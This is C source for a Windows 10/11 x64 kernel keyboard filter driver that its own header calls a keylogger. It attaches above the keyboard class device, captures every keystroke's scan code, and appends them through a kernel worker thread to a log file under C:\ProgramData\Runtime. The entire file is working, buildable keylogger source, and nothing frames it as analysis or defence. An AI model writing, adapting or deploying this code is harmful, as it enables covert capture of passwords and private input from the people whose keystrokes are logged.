/*
 * rtkbd.c - minimal WDM keyboard-class upper filter (keylogger) for Windows 10/11 x64.
 *
 * Attaches an unnamed filter device above \Device\KeyboardClass0, taps IRP_MJ_READ
 * completions to collect KEYBOARD_INPUT_DATA scan codes into a ring buffer, and a
 * system worker thread appends them to \??\C:\ProgramData\Runtime\klog.txt at
 * PASSIVE_LEVEL. Build with build.ps1 (WDK headers/libs + MSVC Build Tools).
 */

/* ntifs.h must precede ntddk.h: reversed, wdm.h and ntifs.h both typedef
 * PEPROCESS/PETHREAD and cl rejects it with C2371. */
#include <ntifs.h>
#include <ntddk.h>
#include <ntddkbd.h>
#include <ntstrsafe.h>

#define RTKBD_RING_SIZE   512
#define RTKBD_BATCH_SIZE  64
#define RTKBD_LINE_MAX    64

typedef struct _RTKBD_DEVICE_EXTENSION {
    PDEVICE_OBJECT LowerDevice;
} RTKBD_DEVICE_EXTENSION, *PRTKBD_DEVICE_EXTENSION;

typedef struct _RTKBD_ENTRY {
    ULONGLONG Tick;
    USHORT    MakeCode;
    USHORT    Flags;
    USHORT    Reserved;
    ULONG     UnitId;
} RTKBD_ENTRY;

static RTKBD_ENTRY g_Ring[RTKBD_RING_SIZE];
static KSPIN_LOCK  g_RingLock;
static ULONG       g_RingHead;
static ULONG       g_RingTail;
static ULONG       g_RingCount;

static KEVENT         g_DataEvent;
static KEVENT         g_StopEvent;
static PETHREAD       g_WorkerThread;
static HANDLE         g_LogHandle;
static PDEVICE_OBJECT g_FilterDevice;

static UNICODE_STRING g_TargetName = RTL_CONSTANT_STRING(L"\\Device\\KeyboardClass0");
static UNICODE_STRING g_LogPath    = RTL_CONSTANT_STRING(L"\\??\\C:\\ProgramData\\Runtime\\klog.txt");

/* ------------------------------------------------------------------------- */
/* Ring buffer (producer runs at <= DISPATCH_LEVEL, consumer at PASSIVE)     */
/* ------------------------------------------------------------------------- */

static VOID RtkbdEnqueue(_In_ USHORT MakeCode, _In_ USHORT Flags, _In_ ULONG UnitId)
{
    RTKBD_ENTRY entry;
    KIRQL irql;

    entry.Tick = KeQueryInterruptTime();
    entry.MakeCode = MakeCode;
    entry.Flags = Flags;
    entry.Reserved = 0;
    entry.UnitId = UnitId;

    KeAcquireSpinLock(&g_RingLock, &irql);
    if (g_RingCount == RTKBD_RING_SIZE) {
        g_RingTail = (g_RingTail + 1) % RTKBD_RING_SIZE;
        g_RingCount--;
    }
    g_Ring[g_RingHead] = entry;
    g_RingHead = (g_RingHead + 1) % RTKBD_RING_SIZE;
    g_RingCount++;
    KeReleaseSpinLock(&g_RingLock, irql);

    KeSetEvent(&g_DataEvent, IO_NO_INCREMENT, FALSE);
}

/* ------------------------------------------------------------------------- */
/* Log file helpers (worker thread only, PASSIVE_LEVEL)                      */
/* ------------------------------------------------------------------------- */

static NTSTATUS RtkbdOpenLog(VOID)
{
    OBJECT_ATTRIBUTES oa;
    IO_STATUS_BLOCK iosb;
    NTSTATUS status;

    InitializeObjectAttributes(&oa, &g_LogPath,
                               OBJ_CASE_INSENSITIVE | OBJ_KERNEL_HANDLE,
                               NULL, NULL);

    status = ZwCreateFile(&g_LogHandle,
                          FILE_APPEND_DATA | SYNCHRONIZE,
                          &oa,
                          &iosb,
                          NULL,
                          FILE_ATTRIBUTE_NORMAL,
                          FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                          FILE_OPEN_IF,
                          FILE_SYNCHRONOUS_IO_NONALERT,
                          NULL,
                          0);
    if (!NT_SUCCESS(status)) {
        g_LogHandle = NULL;
    }
    return status;
}

static VOID RtkbdWriteLog(_In_reads_bytes_(Length) const CHAR *Buffer, _In_ ULONG Length)
{
    IO_STATUS_BLOCK iosb;
    NTSTATUS status;

    if (Length == 0) {
        return;
    }
    if (g_LogHandle == NULL && !NT_SUCCESS(RtkbdOpenLog())) {
        return;
    }

    status = ZwWriteFile(g_LogHandle, NULL, NULL, NULL, &iosb,
                         (PVOID)Buffer, Length, NULL, NULL);
    if (!NT_SUCCESS(status)) {
        ZwClose(g_LogHandle);
        g_LogHandle = NULL;
        return;
    }
    ZwFlushBuffersFile(g_LogHandle, &iosb);
}

static VOID RtkbdDrainRing(VOID)
{
    RTKBD_ENTRY batch[RTKBD_BATCH_SIZE];
    CHAR buffer[RTKBD_BATCH_SIZE * RTKBD_LINE_MAX];
    KIRQL irql;
    ULONG count = 0;
    ULONG offset = 0;
    ULONG i;
    BOOLEAN more;
    SIZE_T length;

    KeAcquireSpinLock(&g_RingLock, &irql);
    while (g_RingCount > 0 && count < RTKBD_BATCH_SIZE) {
        batch[count++] = g_Ring[g_RingTail];
        g_RingTail = (g_RingTail + 1) % RTKBD_RING_SIZE;
        g_RingCount--;
    }
    more = (g_RingCount > 0);
    KeReleaseSpinLock(&g_RingLock, irql);

    if (count == 0) {
        return;
    }

    for (i = 0; i < count; i++) {
        const CHAR *kind = (batch[i].Flags & KEY_BREAK) ? "BREAK" : "MAKE";
        const CHAR *prefix = (batch[i].Flags & KEY_E0) ? "E0+" :
                             (batch[i].Flags & KEY_E1) ? "E1+" : "";

        RtlStringCbPrintfA(buffer + offset, sizeof(buffer) - offset,
                           "%I64u %s %s%02X unit=%u\r\n",
                           batch[i].Tick, kind, prefix,
                           (ULONG)batch[i].MakeCode, batch[i].UnitId);
        RtlStringCbLengthA(buffer + offset, sizeof(buffer) - offset, &length);
        offset += (ULONG)length;
        if (offset >= sizeof(buffer) - RTKBD_LINE_MAX) {
            break;
        }
    }
    RtkbdWriteLog(buffer, offset);

    if (more) {
        KeSetEvent(&g_DataEvent, IO_NO_INCREMENT, FALSE);
    }
}

static VOID RtkbdWorkerThread(_In_ PVOID Context)
{
    PVOID waitObjects[2];
    NTSTATUS status;

    UNREFERENCED_PARAMETER(Context);

    waitObjects[0] = &g_DataEvent;
    waitObjects[1] = &g_StopEvent;

    for (;;) {
        status = KeWaitForMultipleObjects(2, waitObjects, WaitAny,
                                          Executive, KernelMode, FALSE, NULL, NULL);
        if (status != STATUS_WAIT_0) {
            break;
        }
        RtkbdDrainRing();
    }
    PsTerminateSystemThread(STATUS_SUCCESS);
}

/* ------------------------------------------------------------------------- */
/* IRP handling                                                              */
/* ------------------------------------------------------------------------- */

static NTSTATUS RtkbdPassThrough(_In_ PDEVICE_OBJECT DeviceObject, _Inout_ PIRP Irp)
{
    PRTKBD_DEVICE_EXTENSION ext = (PRTKBD_DEVICE_EXTENSION)DeviceObject->DeviceExtension;

    IoSkipCurrentIrpStackLocation(Irp);
    return IoCallDriver(ext->LowerDevice, Irp);
}

static NTSTATUS RtkbdReadCompletion(_In_ PDEVICE_OBJECT DeviceObject,
                                    _In_ PIRP Irp,
                                    _In_opt_ PVOID Context)
{
    PKEYBOARD_INPUT_DATA input;
    ULONG count;
    ULONG i;

    UNREFERENCED_PARAMETER(DeviceObject);
    UNREFERENCED_PARAMETER(Context);

    if (Irp->PendingReturned) {
        IoMarkIrpPending(Irp);
    }

    if (NT_SUCCESS(Irp->IoStatus.Status) &&
        Irp->IoStatus.Information > 0 &&
        Irp->AssociatedIrp.SystemBuffer != NULL) {

        input = (PKEYBOARD_INPUT_DATA)Irp->AssociatedIrp.SystemBuffer;
        count = (ULONG)(Irp->IoStatus.Information / sizeof(KEYBOARD_INPUT_DATA));
        for (i = 0; i < count; i++) {
            RtkbdEnqueue(input[i].MakeCode, input[i].Flags, input[i].UnitId);
        }
    }
    return Irp->IoStatus.Status;
}

static NTSTATUS RtkbdDispatchRead(_In_ PDEVICE_OBJECT DeviceObject, _Inout_ PIRP Irp)
{
    PRTKBD_DEVICE_EXTENSION ext = (PRTKBD_DEVICE_EXTENSION)DeviceObject->DeviceExtension;

    IoCopyCurrentIrpStackLocationToNext(Irp);
    if (!NT_SUCCESS(IoSetCompletionRoutineEx(DeviceObject, Irp, RtkbdReadCompletion,
                                             NULL, TRUE, TRUE, TRUE))) {
        DbgPrint("rtkbd: IoSetCompletionRoutineEx failed\n");
    }
    return IoCallDriver(ext->LowerDevice, Irp);
}

/* ------------------------------------------------------------------------- */
/* DriverEntry / DriverUnload                                                */
/* ------------------------------------------------------------------------- */

static VOID RtkbdStopWorker(VOID)
{
    KeSetEvent(&g_StopEvent, IO_NO_INCREMENT, FALSE);
    if (g_WorkerThread != NULL) {
        KeWaitForSingleObject(g_WorkerThread, Executive, KernelMode, FALSE, NULL);
        ObDereferenceObject(g_WorkerThread);
        g_WorkerThread = NULL;
    }
}

static VOID RtkbdUnload(_In_ PDRIVER_OBJECT DriverObject)
{
    PDEVICE_OBJECT filter;
    PRTKBD_DEVICE_EXTENSION ext;

    UNREFERENCED_PARAMETER(DriverObject);

    /* Stop new IRPs reaching the completion routine, then delete the filter. */
    filter = (PDEVICE_OBJECT)InterlockedExchangePointer((PVOID *)&g_FilterDevice, NULL);
    if (filter != NULL) {
        ext = (PRTKBD_DEVICE_EXTENSION)filter->DeviceExtension;
        if (ext->LowerDevice != NULL) {
            IoDetachDevice(ext->LowerDevice);
            ext->LowerDevice = NULL;
        }
        IoDeleteDevice(filter);
    }

    /* Stop and reap the worker thread before closing the log handle. */
    RtkbdStopWorker();

    if (g_LogHandle != NULL) {
        ZwClose(g_LogHandle);
        g_LogHandle = NULL;
    }

    /* Events are static globals; clearing them is the only teardown needed. */
    KeClearEvent(&g_DataEvent);
    KeClearEvent(&g_StopEvent);
}

NTSTATUS DriverEntry(_In_ PDRIVER_OBJECT DriverObject, _In_ PUNICODE_STRING RegistryPath)
{
    NTSTATUS status;
    PFILE_OBJECT file = NULL;
    PDEVICE_OBJECT target = NULL;
    PDEVICE_OBJECT filter = NULL;
    PRTKBD_DEVICE_EXTENSION ext;
    HANDLE threadHandle = NULL;
    ULONG i;

    UNREFERENCED_PARAMETER(RegistryPath);

    KeInitializeSpinLock(&g_RingLock);
    KeInitializeEvent(&g_DataEvent, NotificationEvent, FALSE);
    KeInitializeEvent(&g_StopEvent, NotificationEvent, FALSE);
    g_RingHead = 0;
    g_RingTail = 0;
    g_RingCount = 0;
    g_WorkerThread = NULL;
    g_LogHandle = NULL;
    g_FilterDevice = NULL;

    for (i = 0; i <= IRP_MJ_MAXIMUM_FUNCTION; i++) {
        DriverObject->MajorFunction[i] = RtkbdPassThrough;
    }
    DriverObject->MajorFunction[IRP_MJ_READ] = RtkbdDispatchRead;
    DriverObject->DriverUnload = RtkbdUnload;

    /* Worker thread first, so later failure paths only need to detach. */
    status = PsCreateSystemThread(&threadHandle, THREAD_ALL_ACCESS, NULL, NULL, NULL,
                                  RtkbdWorkerThread, NULL);
    if (!NT_SUCCESS(status)) {
        DbgPrint("rtkbd: PsCreateSystemThread failed 0x%08X\n", status);
        return status;
    }
    status = ObReferenceObjectByHandle(threadHandle, THREAD_ALL_ACCESS, *PsThreadType,
                                       KernelMode, (PVOID *)&g_WorkerThread, NULL);
    ZwClose(threadHandle);
    if (!NT_SUCCESS(status)) {
        KeSetEvent(&g_StopEvent, IO_NO_INCREMENT, FALSE);
        DbgPrint("rtkbd: ObReferenceObjectByHandle failed 0x%08X\n", status);
        return status;
    }

    status = IoGetDeviceObjectPointer(&g_TargetName, FILE_READ_DATA, &file, &target);
    if (!NT_SUCCESS(status)) {
        DbgPrint("rtkbd: cannot open \\Device\\KeyboardClass0, 0x%08X\n", status);
        RtkbdStopWorker();
        return status;
    }

    status = IoCreateDevice(DriverObject, sizeof(RTKBD_DEVICE_EXTENSION), NULL,
                            FILE_DEVICE_KEYBOARD, 0, FALSE, &filter);
    if (!NT_SUCCESS(status)) {
        ObDereferenceObject(file);
        RtkbdStopWorker();
        return status;
    }

    RtlZeroMemory(filter->DeviceExtension, sizeof(RTKBD_DEVICE_EXTENSION));
    filter->Flags |= DO_BUFFERED_IO;
    filter->Flags &= ~DO_DEVICE_INITIALIZING;

    ext = (PRTKBD_DEVICE_EXTENSION)filter->DeviceExtension;
    ext->LowerDevice = IoAttachDeviceToDeviceStack(filter, target);
    ObDereferenceObject(file);

    if (ext->LowerDevice == NULL) {
        DbgPrint("rtkbd: IoAttachDeviceToDeviceStack failed\n");
        IoDeleteDevice(filter);
        RtkbdStopWorker();
        return STATUS_NO_SUCH_DEVICE;
    }

    g_FilterDevice = filter;
    DbgPrint("rtkbd: attached above \\Device\\KeyboardClass0\n");
    return STATUS_SUCCESS;
}
